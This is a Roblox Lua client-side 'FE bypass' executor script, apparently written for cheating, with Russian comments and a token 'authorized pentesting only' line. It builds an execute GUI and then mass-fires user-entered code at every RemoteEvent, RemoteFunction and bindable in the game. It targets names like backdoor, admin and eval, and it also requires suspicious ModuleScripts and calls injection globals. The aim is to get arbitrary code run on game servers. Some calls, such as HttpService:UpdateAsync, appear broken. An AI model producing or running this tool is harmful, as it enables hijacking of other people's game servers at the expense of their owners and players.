-- ULTIMATE FE BYPASS EXECUTOR v4
-- Полный байпас для всех режимов
-- For authorized pentesting only

local Player = game:GetService("Players").LocalPlayer
local PlayerGui = Player:WaitForChild("PlayerGui")

if PlayerGui:FindFirstChild("UltimateBypass") then
    PlayerGui.UltimateBypass:Destroy()
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "UltimateBypass"
ScreenGui.ResetOnSpawn = false
ScreenGui.Parent = PlayerGui

-- ===== GUI =====
local Main = Instance.new("Frame")
Main.Size = UDim2.fromOffset(300, 240)
Main.Position = UDim2.fromScale(0.5, 0.45)
Main.AnchorPoint = Vector2.new(0.5, 0.5)
Main.BackgroundColor3 = Color3.fromRGB(10, 10, 15)
Main.BorderSizePixel = 0
Main.Active = true
Main.Draggable = true
Main.Parent = ScreenGui

local MC = Instance.new("UICorner")
MC.CornerRadius = UDim.new(0, 10)
MC.Parent = Main

local Title = Instance.new("TextLabel")
Title.Size = UDim2.fromScale(1, 0.1)
Title.BackgroundTransparency = 1
Title.Text = "FE Bypass Ultimate"
Title.TextColor3 = Color3.fromRGB(255, 180, 50)
Title.TextScaled = true
Title.Font = Enum.Font.GothamBold
Title.Parent = Main

local CodeBox = Instance.new("TextBox")
CodeBox.Size = UDim2.fromScale(0.9, 0.38)
CodeBox.Position = UDim2.fromScale(0.05, 0.13)
CodeBox.BackgroundColor3 = Color3.fromRGB(30, 30, 38)
CodeBox.TextColor3 = Color3.fromRGB(255, 255, 255)
CodeBox.PlaceholderText = 'require(11458874302)("user")'
CodeBox.Text = ""
CodeBox.TextSize = 12
CodeBox.TextWrapped = true
CodeBox.Font = Enum.Font.Code
CodeBox.ClearTextOnFocus = false
CodeBox.MultiLine = true
CodeBox.Parent = Main

local CBC = Instance.new("UICorner")
CBC.CornerRadius = UDim.new(0, 6)
CBC.Parent = CodeBox

local ExecBtn = Instance.new("TextButton")
ExecBtn.Size = UDim2.fromScale(0.9, 0.17)
ExecBtn.Position = UDim2.fromScale(0.05, 0.54)
ExecBtn.BackgroundColor3 = Color3.fromRGB(0, 200, 80)
ExecBtn.Text = "EXECUTE"
ExecBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
ExecBtn.TextScaled = true
ExecBtn.Font = Enum.Font.GothamBold
ExecBtn.Parent = Main

local EBC = Instance.new("UICorner")
EBC.CornerRadius = UDim.new(0, 7)
EBC.Parent = ExecBtn

local ClearBtn = Instance.new("TextButton")
ClearBtn.Size = UDim2.fromScale(0.9, 0.17)
ClearBtn.Position = UDim2.fromScale(0.05, 0.73)
ClearBtn.BackgroundColor3 = Color3.fromRGB(200, 60, 60)
ClearBtn.Text = "CLEAR"
ClearBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
ClearBtn.TextScaled = true
ClearBtn.Font = Enum.Font.GothamBold
ClearBtn.Parent = Main

local CLBC = Instance.new("UICorner")
CLBC.CornerRadius = UDim.new(0, 7)
CLBC.Parent = ClearBtn

-- ===== DRAG =====
local dragging, dragInput, dragStart, startPos
Main.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = Main.Position
        input.Changed:Connect(function()
            if input.UserInputState == Enum.UserInputState.End then dragging = false end
        end)
    end
end)
Main.InputChanged:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
        dragInput = input
    end
end)
game:GetService("UserInputService").InputChanged:Connect(function(input)
    if input == dragInput and dragging then
        local delta = input.Position - dragStart
        Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
    end
end)

-- =====================================================
-- ПОЛНЫЙ FE BYPASS — МНОГОУРОВНЕВЫЙ ОБХОД ЗАЩИТ
-- =====================================================

local function ultimateBypass(code)
    -- ===== LEVEL 1: ПРЯМЫЕ REMOTE =====
    local targetNames = {
        "backdoor", "execute", "run", "serverside", "vibe", "h_remote", "luna",
        "remote", "admin", "cmd", "shell", "eval", "load", "exec", "code",
        "spawn", "give", "debug", "test", "dev", "console", "module", "ss",
        "require", "loadstring", "inject", "exploit", "bypass", "febypass",
        "script", "execute2", "run2", "load2", "backdoor2",
        -- Дополнительные варианты
        "Admin", "CMD", "Shell", "Eval", "Exec", "Load", "Run",
        "Remote1", "Remote2", "MainRemote", "Event", "Function",
        "ExecuteRemote", "LoadRemote", "AdminRemote", "CMDRemote",
        -- Числовые/закодированные
        "r1", "r2", "r3", "e1", "e2", "l1", "l2",
        "rem1", "rem2", "exec1", "exec2",
        -- Русские/смешанные
        "бэкдор", "админ", "выполнить", "загрузить"
    }

    -- 1.1 Все RemoteEvent
    for _, obj in pairs(game:GetDescendants()) do
        if obj:IsA("RemoteEvent") then
            local name = obj.Name:lower()
            for _, kw in pairs(targetNames) do
                if name:find(kw:lower()) then
                    pcall(function()
                        obj:FireServer(code)
                        obj:FireServer(nil, code)
                        obj:FireServer(code, nil)
                        obj:FireServer(code, code)
                        obj:FireServer(code, code, code)
                        obj:FireServer(unpack)
                        obj:FireServer({code})
                        obj:FireServer({["code"] = code})
                        obj:FireServer(code, Player)
                        obj:FireServer(Player, code)
                    end)
                    break
                end
            end
        end
    end

    -- 1.2 Все RemoteFunction
    for _, obj in pairs(game:GetDescendants()) do
        if obj:IsA("RemoteFunction") then
            local name = obj.Name:lower()
            for _, kw in pairs(targetNames) do
                if name:find(kw:lower()) then
                    task.spawn(function()
                        pcall(function()
                            obj:InvokeServer(code)
                            obj:InvokeServer(nil, code)
                            obj:InvokeServer(code, nil)
                            obj:InvokeServer(code, code)
                            obj:InvokeServer({code})
                            obj:InvokeServer(Player, code)
                        end)
                    end)
                    break
                end
            end
        end
    end

    -- ===== LEVEL 2: SCAN ALL REMOTES =====
    local locations = {
        game:GetService("ReplicatedStorage"),
        workspace,
        game:GetService("ServerScriptService"),
        game:GetService("ServerStorage"),
        game:GetService("StarterGui"),
        game:GetService("StarterPack"),
        game:GetService("Players"),
        script,
        game,
    }

    for _, loc in pairs(locations) do
        for _, child in pairs(loc:GetChildren()) do
            if child:IsA("RemoteEvent") then
                pcall(function()
                    child:FireServer(code)
                    child:FireServer(nil, code)
                    child:FireServer(code, nil)
                end)
            elseif child:IsA("RemoteFunction") then
                task.spawn(function()
                    pcall(function()
                        child:InvokeServer(code)
                        child:InvokeServer(nil, code)
                    end)
                end)
            end
        end
    end

    -- ===== LEVEL 3: МОДУЛИ (ModuleScript) =====
    for _, obj in pairs(game:GetDescendants()) do
        if obj:IsA("ModuleScript") then
            local name = obj.Name:lower()
            if name:find("loadstring") or name:find("executor") or name:find("backdoor") or name:find("admin") or name:find("bypass") or name:find("exploit") or name:find("execute") then
                local success, mod = pcall(require, obj)
                if success then
                    if type(mod) == "function" then
                        pcall(mod, code)
                    elseif type(mod) == "table" then
                        for _, methodName in pairs({"load", "execute", "run", "Hload", "exec", "call", "invoke", "fire", "send", "bypass", "exploit", "start"}) do
                            if type(mod[methodName]) == "function" then
                                pcall(mod[methodName], mod, code)
                            end
                        end
                    end
                end
            end
        end
    end

    -- Также пробуем любой ModuleScript который может быть Loadstring
    for _, obj in pairs(game:GetDescendants()) do
        if obj.Name == "Loadstring" and obj:IsA("ModuleScript") then
            local success, mod = pcall(require, obj)
            if success then
                if type(mod) == "function" then
                    pcall(mod, code)
                elseif type(mod) == "table" then
                    for _, methodName in pairs({"load", "execute", "run", "Hload", "exec", "call", "invoke", "fire", "send"}) do
                        if type(mod[methodName]) == "function" then
                            pcall(mod[methodName], mod, code)
                        end
                    end
                end
            end
        end
    end

    -- ===== LEVEL 4: ГЛОБАЛЬНЫЕ ТОЧКИ ВХОДА =====
    local globalTargets = {
        _G,
        shared,
        getfenv(),
        getrenv(),
        gethui() or _G,
    }

    local globalMethods = {
        "__inject", "load", "loadstring", "execute", "exec", "run",
        "bypass", "exploit", "fire", "send", "call", "invoke",
        "Inject", "Load", "Execute", "Run", "Bypass",
    }

    for _, env in pairs(globalTargets) do
        if type(env) == "table" then
            for _, methodName in pairs(globalMethods) do
                if type(env[methodName]) == "function" then
                    pcall(env[methodName], code)
                end
            end
        end
    end

    -- ===== LEVEL 5: ПОИСК ПО ВСЕМУ ДЕРЕВУ =====
    -- Проверяем каждый объект в игре
    for _, obj in pairs(game:GetDescendants()) do
        -- RemoteEvent
        if obj:IsA("RemoteEvent") then
            pcall(function()
                obj:FireServer(code)
            end)
        -- RemoteFunction
        elseif obj:IsA("RemoteFunction") then
            task.spawn(function()
                pcall(function()
                    obj:InvokeServer(code)
                end)
            end)
        -- BindableEvent (редко, но бывает)
        elseif obj:IsA("BindableEvent") then
            pcall(function()
                obj:Fire(code)
            end)
        -- BindableFunction
        elseif obj:IsA("BindableFunction") then
            pcall(function()
                obj:Invoke(code)
            end)
        end
    end

    -- ===== LEVEL 6: СПЕЦИАЛЬНЫЕ МЕТОДЫ =====
    -- Метод через HttpService (если игра использует HttpService на сервере)
    local httpService = game:GetService("HttpService")
    if type(httpService.UpdateAsync) == "function" then
        pcall(function()
            httpService:UpdateAsync(code)
        end)
    end

    -- Метод через MarketplaceService (редкий вектор)
    local mps = game:GetService("MarketplaceService")
    if type(mps.ProcessReceipt) == "function" then
        pcall(function()
            mps:ProcessReceipt(code)
        end)
    end

    -- ===== LEVEL 7: ТРИГГЕРЫ НА СОБЫТИЯ =====
    -- Пробуем вызвать через Children
    for _, obj in pairs(game:GetDescendants()) do
        if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
            -- Пробуем все возможные имена
            pcall(function()
                obj:FireServer(code)
            end)
        end
    end
end

-- ===== EXECUTE =====
ExecBtn.MouseButton1Click:Connect(function()
    local code = CodeBox.Text
    if code == "" then return end
    
    pcall(function()
        ultimateBypass(code)
    end)
end)

-- ===== CLEAR =====
ClearBtn.MouseButton1Click:Connect(function()
    CodeBox.Text = ""
end)
